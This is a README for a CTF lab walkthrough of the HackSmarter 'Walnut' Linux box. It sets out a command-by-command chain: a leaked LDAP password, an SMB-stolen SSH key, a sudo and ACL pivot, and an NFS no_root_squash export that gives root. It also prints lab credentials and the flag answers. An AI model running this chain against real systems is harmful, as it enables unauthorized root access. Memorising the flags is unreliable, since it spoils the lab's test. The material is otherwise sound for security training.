<div align="center">

<img src="assets/walnut-hero.gif" alt="Walnut exploitation demo: LDAP password leak to SMB loot, localjob3 ACL, NFS no_root_squash, root" width="920"/>

# Walnut — HackSmarter Labs Walkthrough

**Assumed-breach Linux box · LDAP password leak → SMB home loot → SSH key → localjob3 ACL → NFS `no_root_squash` → root**

[![Platform](https://img.shields.io/badge/PLATFORM-HackSmarter%20Labs-7c3aed?style=for-the-badge)](https://www.hacksmarter.org/)
[![Difficulty](https://img.shields.io/badge/DIFFICULTY-Medium-f59e0b?style=for-the-badge)](#)
[![Category](https://img.shields.io/badge/CATEGORY-Linux%20%C2%B7%20LDAP%20%C2%B7%20SMB%20%C2%B7%20NFS-0ea5e9?style=for-the-badge)](#)
[![Status](https://img.shields.io/badge/STATUS-ROOTED-22c55e?style=for-the-badge)](#)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Target:** `10.0.29.14` (`walnut.local`, NetBIOS `WALNUT`)  
**Date:** 2026-12-19 UTC  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](Walnut_Walkthrough.txt) · [🧭 Step-by-Step Guide](Guide.md) · [✅ Answers](answers.txt) · [🗂 Evidence](evidence/)

</div>

---

## 🏆 Answers at a Glance

| Question | Answer | Where it came from |
| :--- | :--- | :--- |
| **What is the user flag?** | `c3dcdda3950b1eca68477ce65da82392` | `/home/automation/user.txt` via SMB share `automation` |
| **What is the root flag?** | `f42a447b64f431b99d7fe59f65f71bc7` | `/root/root.txt` via NFS `no_root_squash` export |

---

## 🧭 Table of Contents

- [🗺️ Attack Path](#️-attack-path)
- [📸 Screenshot Walkthrough](#-screenshot-walkthrough)
- [🧩 Key Vulnerabilities](#-key-vulnerabilities)
- [⚡ Hero Commands](#-hero-commands)
- [📂 Repository Structure](#-repository-structure)
- [🧹 Cleanup Verification](#-cleanup-verification)

---

## 🗺️ Attack Path

```mermaid
flowchart LR
    A["larryburns<br/>assumed-breach creds"] -->|"LDAP bind uid=..."| B["LDAP dump"]
    B -->|"description leak"| C["automation old password"]
    C -->|"SMB auth"| D["automation share"]
    D -->|"user.txt + id_rsa"| E["SSH as automation"]
    E -->|"runScript.sh + .hidden md5"| F["localjob3 pivot"]
    F -->|"sudo NOPASSWD + ACL"| G["/etc/exports writable"]
    G -->|"add no_root_squash"| H["NFS /root export"]
    H -->|"read + authorized_keys"| I["ROOT"]
```

```text
larryburns / IloveMontgommery!  ──▶  LDAP bind (uid=larryburns,ou=people,dc=walnut,dc=local)
                                      │
                                      ▼
                        LDAP description: old pw asdh023incasdahff9
                                      │
                                      ▼
                    SMB automation share: user.txt + .ssh/id_rsa + runScript.sh
                                      │
                                      ▼
                         SSH as automation with id_rsa
                                      │
                                      ▼
                 runScript.sh + .hidden/<md5(username)> → localjob3
                                      │
                                      ▼
           sudo NOPASSWD restart NFS  +  getfacl: user:localjob3:rw- on /etc/exports
                                      │
                                      ▼
                 /root *(rw,sync,no_root_squash,no_subtree_check)
                                      │
                                      ▼
                   NFS read /root/root.txt  →  authorized_keys  →  root SSH
```

---

## 📸 Screenshot Walkthrough

> Screenshots are rendered from the actual command output saved under [`evidence/`](evidence/).

<table>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/01-recon.png" alt="Nmap full TCP scan showing SSH, LDAP, SMB, NFS and RPC ports"/>
      <br/><sub><b>01 · Recon</b> — full TCP scan finds SSH, SMB, LDAP, NFS and RPC services.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/02-ldap-leak.png" alt="LDAP dump leaking automation old password in description attribute"/>
      <br/><sub><b>02 · LDAP leak</b> — OpenLDAP bind works with <code>uid=larryburns,ou=people,...</code> and leaks the old <code>automation</code> password.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/03-smb-loot.png" alt="SMB automation share listing user.txt, runScript.sh and id_rsa"/>
      <br/><sub><b>03 · SMB loot</b> — the <code>automation</code> share exposes <code>user.txt</code>, <code>scripts/runScript.sh</code> and the SSH private key.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/04-user-flag.png" alt="User flag and runScript.sh password wrapper source"/>
      <br/><sub><b>04 · User flag + pivot script</b> — <code>user.txt</code> and the <code>su</code> wrapper that feeds <code>.hidden/&lt;md5&gt;</code> passwords.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/05-localjob3-acl.png" alt="localjob3 sudo rule and getfacl ACL on /etc/exports"/>
      <br/><sub><b>05 · localjob3 + ACL</b> — the NFS restart sudo rule and the hidden <code>user:localjob3:rw-</code> ACL on <code>/etc/exports</code>.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/06-nfs-root.png" alt="NFS root export, NetExec root escape and root flag"/>
      <br/><sub><b>06 · NFS root escape</b> — <code>/root</code> exported with <code>no_root_squash</code>; NetExec reads the root flag.</sub>
    </td>
  </tr>
  <tr>
    <td colspan="2" align="center" valign="top">
      <img src="assets/screenshots/07-root-shell.png" alt="Root SSH proof and cleanup verification"/>
      <br/><sub><b>07 · Root proof + cleanup</b> — <code>uid=0(root)</code> confirmed; afterward the export and root key were removed and automation SSH still works.</sub>
    </td>
  </tr>
</table>

---

## 🧩 Key Vulnerabilities

| # | Finding | Impact |
| :---: | :--- | :--- |
| 1 | Plaintext old password in LDAP `description` of `automation` | Credential disclosure through an authenticated LDAP bind |
| 2 | Password reuse: leaked password still opened SMB | Read/write access to `automation` home directory |
| 3 | SSH private key stored in readable SMB home | Direct shell as `automation` |
| 4 | `runScript.sh` feeds `.hidden/<md5(username)>` passwords into `su` | Arbitrary command execution as `localjob1`–`localjob4` |
| 5 | Stale `.bak` password file for `localjob3` still valid | Access to a more privileged local account |
| 6 | `localjob3` can `sudo` restart NFS + has `rw-` ACL on `/etc/exports` | Ability to add an attacker-controlled NFS export |
| 7 | `/root` exported with `no_root_squash` | Remote root file read/write leading to root SSH |

---

## ⚡ Hero Commands

```bash
# 1. LDAP bind (larryburns supplied credentials)
ldapwhoami -x -H ldap://10.0.29.14 \
  -D 'uid=larryburns,ou=people,dc=walnut,dc=local' \
  -w 'IloveMontgommery!'

# 2. Dump the directory and find automation's old password
ldapsearch -x -H ldap://10.0.29.14 \
  -D 'uid=larryburns,ou=people,dc=walnut,dc=local' \
  -w 'IloveMontgommery!' -b 'dc=walnut,dc=local' -LLL '*' '+' \
  | grep -A2 'uid=automation'

# 3. SMB loot + SSH as automation
smbclient //10.0.29.14/automation -U 'automation%asdh023incasdahff9' -m SMB3 \
  -c 'recurse ON; prompt OFF; ls'
chmod 600 id_rsa && ssh -i id_rsa automation@10.0.29.14

# 4. Pivot to localjob3 (use .bak password) and inspect sudo + ACL
cd /home/automation/scripts
./runScript.sh localjob3 "echo vyZzRcreRGDjbq9t19Tb | sudo -S -l"
getfacl /etc/exports

# 5. Export /root with no_root_squash and restart NFS
./runScript.sh localjob3 "echo '/root *(rw,sync,no_root_squash,no_subtree_check)' >> /etc/exports && \
  sudo /usr/bin/systemctl restart nfs-kernel-server.service"

# 6. Read root flag with NetExec NFS and prove root
nxc nfs 10.0.29.14 --get-file '/root/root.txt' root.txt
cat root.txt
```

---

## 📂 Repository Structure

```text
Walnut-HackSmarter-Labs-Walkthrough/
├── README.md                  ← you are here (animated overview + screenshots)
├── Guide.md                   ← detailed step-by-step teaching guide
├── Walnut_Walkthrough.txt     ← plain-text engagement notes, dead ends, lessons
├── answers.txt                ← clean question → answer mapping
├── assets/
│   ├── walnut-hero.gif        ← animated attack-chain hero
│   └── screenshots/           ← 7 terminal-style evidence renders
└── evidence/                  ← raw nmap, LDAP, SMB, NFS, SSH and cleanup logs
```

| File | Description |
| :--- | :--- |
| [`Walnut_Walkthrough.txt`](Walnut_Walkthrough.txt) | Full human-style engagement notes: every command, output, dead end, lesson and evidence index |
| [`Guide.md`](Guide.md) | Step-by-step teaching guide for every phase and tool |
| [`answers.txt`](answers.txt) | Clean question → answer list with exact sources |
| [`assets/walnut-hero.gif`](assets/walnut-hero.gif) | Animated overview of the exploit chain |
| [`assets/screenshots/`](assets/screenshots/) | Rendered terminal evidence for each stage |
| [`evidence/`](evidence/) | Raw scan output, LDAP dump, SMB loot, root proof, cleanup verification |

---

## 🧹 Cleanup Verification

- `/root/.ssh/authorized_keys` restored to its original **0-byte** state.
- `/root` export removed from `/etc/exports`; `nfs-kernel-server.service` restarted.
- `localjob3` live `.hidden` password file restored to empty (original `.bak` kept).
- Generated log files, temporary files and the throwaway root key removed.
- Root SSH is denied again (`Permission denied (publickey,password)`) while automation SSH still works.

---

## ⚠️ Disclaimer

This walkthrough documents an **authorized CTF lab environment**. Do not test
these techniques against systems without explicit written permission.
